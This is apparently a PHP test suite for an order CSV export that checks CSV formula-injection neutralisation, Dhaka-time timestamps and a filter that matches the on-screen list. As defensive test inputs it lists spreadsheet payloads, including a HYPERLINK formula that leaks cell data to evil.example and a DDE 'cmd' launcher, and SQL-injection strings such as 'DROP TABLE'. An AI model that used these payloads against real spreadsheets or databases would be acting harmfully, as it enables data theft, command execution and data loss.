<?php
/**
 * §15 order CSV export and §16 CSV formula-injection defence: cell
 * neutralisation, row shape, Dhaka timestamps, a real CSV round trip, and —
 * against a real database — that the export uses the same filter and sort as
 * the on-screen list.
 */

require_once __DIR__ . '/../../public/api/utils/order_export.php';

if (!defined('ALLOWED_PAYMENT_METHODS')) {
    // config.php defines this; the test harness does not load config.php.
    define('ALLOWED_PAYMENT_METHODS', ['cod', 'bkash', 'nagad', 'rocket', 'upay']);
}

T::group('export: formula triggers are neutralised with a leading apostrophe');
foreach ([
    '=1+1',
    '+8801712345678',
    '-2+3',
    '@SUM(A1:A9)',
    '=HYPERLINK("https://evil.example/?"&A2,"click")',
    "=cmd|' /C calc'!A0",
    "\t=1",
    "\r=1",
    "\n=1",
    ' =1+1',
    "\u{00A0}=1+1",
    "\u{3000}=1+1",
    "\u{FF1D}1+1",
] as $evil) {
    T::same("'" . $evil, csvSafeCell($evil), 'neutralised: ' . json_encode($evil, JSON_UNESCAPED_UNICODE));
}

T::group('export: ordinary text passes through unchanged');
foreach (['রহিম উদ্দিন', 'a=b', 'someone@example.com', '01712345678', 'Mirpur-10, Dhaka', ''] as $plain) {
    T::same($plain, csvSafeCell($plain), 'unchanged: ' . json_encode($plain, JSON_UNESCAPED_UNICODE));
}

T::group('export: HTML-encoded storage is decoded before the check, not after');
T::same("'=HYPERLINK(\"x\")", csvSafeCell('&#61;HYPERLINK(&quot;x&quot;)'), 'an entity-encoded "=" is still caught');
T::same('Rahim & Sons', csvSafeCell('Rahim &amp; Sons'), 'sanitize()-encoded text reads naturally');

T::group('export: invalid UTF-8 is treated as unsafe');
T::same("'\xC3\x28", csvSafeCell("\xC3\x28"), 'a malformed byte sequence is prefixed rather than trusted');

T::group('export: stored timestamps render as Asia/Dhaka wall-clock time');
$dhakaTz = new DateTimeZone(ORDER_TZ);
foreach ([0, 14400, -3600] as $off) {
    $stored = date('Y-m-d H:i:s', (new DateTimeImmutable('2026-03-01 23:30:00', $dhakaTz))->getTimestamp() + $off);
    T::same('2026-03-01 23:30:00', orderDbToDhaka($stored, $off), "round-trips with a database clock offset of {$off}s");
}
T::same('', orderDbToDhaka(null, 0), 'a missing timestamp is an empty cell');
T::same('', orderDbToDhaka('0000-00-00 00:00:00', 0), 'a zero date is an empty cell, not year -1');

T::group('export: one row has one cell per header, in order');
$sample = [
    'order_id' => 'IMD1',
    'customer_name' => '=HYPERLINK("x")',
    'customer_phone' => '01712345678',
    'customer_email' => null,
    'district' => 'ঢাকা',
    'address' => "House 5, Road \"7\"\nMirpur",
    'items' => 'টি-শার্ট (L) x2; ক্যাপ x1',
    'subtotal' => '1500.00', 'delivery' => '60', 'discount' => null, 'total' => '1560.5',
    'payment' => 'cod', 'payment_status' => 'pending', 'settlement_status' => 'not_collected',
    'status' => 'shipped', 'courier_name' => 'Steadfast', 'tracking_number' => 'SF123',
    'created_at' => date('Y-m-d H:i:s', (new DateTimeImmutable('2026-03-01 18:30:00', $dhakaTz))->getTimestamp()),
    'confirmed_at' => null, 'paid_at' => null, 'dispatched_at' => null, 'delivered_at' => null, 'settled_at' => null,
];
$row = orderExportRow($sample, 0);
$col = array_flip(ORDER_EXPORT_HEADERS);
T::same(count(ORDER_EXPORT_HEADERS), count($row), 'cell count matches the header');
T::same("'=HYPERLINK(\"x\")", $row[$col['Customer']], 'a hostile customer name is neutralised');
T::same('2026-03-01 18:30:00', $row[$col['Placed at (Asia/Dhaka)']], 'placed-at is Dhaka time');
T::same('1500.00', $row[$col['Subtotal (BDT)']], 'money has two decimals');
T::same('0.00', $row[$col['Discount (BDT)']], 'a missing discount is zero, not blank');
T::same('1560.50', $row[$col['Total (BDT)']], 'total is normalised');
T::same('dispatched', $row[$col['Fulfilment']], 'the legacy "shipped" is reported as dispatched');
T::same('shipped', $row[$col['Stored status']], 'and the stored value is kept alongside');
T::same('not_collected', $row[$col['COD settlement (COD orders only)']], 'COD settlement is shown for COD');
T::same('', $row[$col['Delivered at']], 'an unset timestamp is blank');

$prepaid = orderExportRow(['payment' => 'bkash', 'settlement_status' => 'not_collected'] + $sample, 0);
T::same('', $prepaid[$col['COD settlement (COD orders only)']],
    'a prepaid order does not read "not_collected", which would look like missing money');

T::group('export: a row survives a real CSV writer and reader intact');
$fh = fopen('php://memory', 'w+b');
fputcsv($fh, ORDER_EXPORT_HEADERS, ',', '"', '');
fputcsv($fh, $row, ',', '"', '');
rewind($fh);
T::same(ORDER_EXPORT_HEADERS, fgetcsv($fh, 0, ',', '"', ''), 'the header reads back');
T::same($row, fgetcsv($fh, 0, ',', '"', ''), 'a multi-line address, quotes, commas and Bangla read back unchanged');
fclose($fh);

// ── Against a real database ────────────────────────────────────────────────
$pdo = testDb();
if ($pdo === null) {
    T::group('export/db: SKIPPED (no test database available)');
    return;
}

testResetSchema($pdo);
orderWorkflowSchema($pdo);
foreach (['customer_email VARCHAR(200) DEFAULT NULL', 'courier_name VARCHAR(50) DEFAULT NULL',
          'tracking_number VARCHAR(100) DEFAULT NULL'] as $ddl) {
    $pdo->exec("ALTER TABLE orders ADD COLUMN $ddl");
}

$offset = dbClockOffset($pdo);
$toDb = static function (string $dhaka) use ($dhakaTz, $offset): string {
    return date('Y-m-d H:i:s', (new DateTimeImmutable($dhaka, $dhakaTz))->getTimestamp() + $offset);
};

$insert = $pdo->prepare(
    "INSERT INTO orders (order_id, customer_name, customer_phone, customer_email, district, address,
                         subtotal, delivery, discount, total, payment, payment_status, status, courier_name, created_at)
     VALUES (?, ?, ?, ?, 'Dhaka', 'Road 1', ?, 60, 0, ?, ?, ?, ?, ?, ?)"
);
foreach ([
    ['EXP1', 'Rahim', '01711111111', 'rahim@example.com', 1000, 1060, 'cod', 'pending', 'pending', null, '2026-03-01 12:00:00'],
    ['EXP2', '=HYPERLINK("x")', '01722222222', null, 500, 560, 'bkash', 'paid', 'shipped', 'Steadfast', '2026-03-02 12:00:00'],
    ['EXP3', 'Karim', '01733333333', null, 200, 260, 'cod', 'pending', 'delivered', 'Pathao', '2026-03-03 12:00:00'],
    ['EXP4', 'Rahima', '01744444444', null, 300, 360, 'cod', 'pending', 'cancelled', null, '2026-03-04 12:00:00'],
] as $o) {
    $o[10] = $toDb($o[10]);
    $insert->execute($o);
}
$ids = $pdo->query("SELECT order_id, id FROM orders")->fetchAll(PDO::FETCH_KEY_PAIR);

$item = $pdo->prepare("INSERT INTO order_items (order_id, product_name, variant, quantity, price, total) VALUES (?, ?, ?, ?, 0, 0)");
$item->execute([$ids['EXP1'], 'টি-শার্ট', 'L', 2]);
$item->execute([$ids['EXP1'], 'ক্যাপ', '', 1]);
// Enough long Bangla names to exceed GROUP_CONCAT's 1024-byte default.
for ($i = 1; $i <= 60; $i++) {
    $item->execute([$ids['EXP3'], "প্রিমিয়াম কটন পাঞ্জাবি সংস্করণ নম্বর $i", null, 1]);
}

$export = static function (array $q) use ($pdo): array {
    return orderExportStatement($pdo, orderListFilter($pdo, $q), orderListOrderBy($q))->fetchAll();
};
$exportIds = static function (array $q) use ($export): array {
    return array_column($export($q), 'order_id');
};
// What the paged list selects for the same query string.
$listIds = static function (array $q) use ($pdo): array {
    $f = orderListFilter($pdo, $q);
    $stmt = $pdo->prepare("SELECT order_id FROM orders WHERE {$f['where']} " . orderListOrderBy($q));
    $stmt->execute($f['params']);
    return $stmt->fetchAll(PDO::FETCH_COLUMN);
};

T::group('export/db: the export selects exactly what the list selects, in the same order');
foreach ([
    'no filter, newest first' => [[], ['EXP4', 'EXP3', 'EXP2', 'EXP1']],
    'oldest first' => [['dir' => 'asc'], ['EXP1', 'EXP2', 'EXP3', 'EXP4']],
    'status' => [['status' => 'shipped'], ['EXP2']],
    'search by name matches substrings' => [['search' => 'Rahim'], ['EXP4', 'EXP1']],
    'search by phone' => [['search' => '01733'], ['EXP3']],
    'search by email' => [['search' => 'rahim@'], ['EXP1']],
    'payment method' => [['paymentMethod' => 'bkash'], ['EXP2']],
    'courier' => [['courier' => 'Steadfast'], ['EXP2']],
    'custom Dhaka date range, inclusive' => [['range' => 'custom', 'from' => '2026-03-02', 'to' => '2026-03-03'], ['EXP3', 'EXP2']],
] as $label => [$q, $expected]) {
    T::same($expected, $exportIds($q), "$label: export");
    T::same($exportIds($q), $listIds($q), "$label: list agrees");
}

T::group('export/db: hostile or malformed filters cannot widen or break the query');
T::same([], $exportIds(['status' => "' OR 1=1 -- "]), 'an injected status is a literal that matches nothing');
T::same(4, count($exportIds(['paymentMethod' => 'bogus'])), 'an unknown payment method is ignored, not matched');
T::same(4, count($exportIds(['sort' => 'id; DROP TABLE orders', 'dir' => 'sideways'])), 'a hostile sort falls back safely');
$warnings = [];
set_error_handler(static function (int $no, string $msg) use (&$warnings): bool {
    $warnings[] = $msg;
    return true;
});
$arrayResult = $exportIds(['status' => ['shipped'], 'search' => ['x']]);
restore_error_handler();
T::same([], $warnings, 'array-shaped parameters raise no "Array to string" warning');
T::same(4, count($arrayResult), 'and are ignored rather than cast to the string "Array"');

T::group('export/db: item summaries are complete');
$rows = [];
foreach ($export([]) as $r) {
    $rows[$r['order_id']] = $r;
}
T::same('টি-শার্ট (L) x2; ক্যাপ x1', $rows['EXP1']['items'], 'items list product, variant and quantity in order');
T::same(59, substr_count((string) $rows['EXP3']['items'], '; '), 'a 60-item order is not truncated at 1024 bytes');
T::same('', (string) ($rows['EXP4']['items'] ?? ''), 'an order without items has an empty summary');

T::group('export/db: rows from the database are neutralised end to end');
$hostile = orderExportRow($rows['EXP2'], $offset);
T::same("'=HYPERLINK(\"x\")", $hostile[$col['Customer']], 'the stored hostile name leaves as inert text');
T::same('2026-03-02 12:00:00', $hostile[$col['Placed at (Asia/Dhaka)']], 'placed-at converts back to the Dhaka time it was stored at');
